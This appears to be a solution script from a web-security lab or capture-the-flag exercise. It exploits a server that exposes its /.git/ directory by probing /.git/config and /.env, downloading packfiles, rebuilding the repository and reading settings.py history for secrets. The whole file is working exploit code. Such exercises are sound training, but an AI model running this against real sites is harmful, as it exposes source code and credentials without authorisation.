"""41 Deployment misconfiguration: the web root is a git working copy and /.git/ is served.
Download the repository metadata + packfile, then read the history locally with git."""
import shutil
import subprocess
import tempfile
from pathlib import Path
import requests
from common import BASE, step, show, find_flag, done

ROOT = f"{BASE}/deploy"

step("Check for an exposed .git directory")
for p in ["/.git/HEAD", "/.git/config", "/.env"]:
    r = requests.get(ROOT + p)
    print(f"    {p:14} -> {r.status_code} {r.text.strip()[:60]!r}")

out = Path(tempfile.mkdtemp()) / "repo"
for d in ["refs/heads", "refs/tags", "objects/pack", "objects/info"]:
    (out / ".git" / d).mkdir(parents=True)        # git refuses a .git without refs/


def grab(rel):
    r = requests.get(f"{ROOT}/.git/{rel}")
    if r.ok:
        dst = out / ".git" / rel
        dst.parent.mkdir(parents=True, exist_ok=True)
        dst.write_bytes(r.content)
    return r


step("Fetch fixed-name files, then follow what they reference")
for rel in ["HEAD", "config", "packed-refs", "refs/heads/main", "objects/info/packs"]:
    print(f"    {rel:20} -> {grab(rel).status_code}")
packs = (out / ".git/objects/info/packs").read_text().split()
pack_names = [p for p in packs if p.endswith(".pack")]
show("packs listed", pack_names)
for pk in pack_names:
    grab(f"objects/pack/{pk}")
    grab(f"objects/pack/{pk[:-5]}.idx")

step("Repository rebuilt. Read the history")
log = subprocess.run(["git", "-C", str(out), "log", "--oneline"], capture_output=True, text=True)
show("git log", log.stdout or log.stderr)
diff = subprocess.run(["git", "-C", str(out), "log", "-p", "--", "settings.py"],
                      capture_output=True, text=True).stdout
show("settings.py history", "\n".join(l for l in diff.splitlines() if l.startswith(("+", "-"))))
shutil.rmtree(out.parent)
done(find_flag(diff))
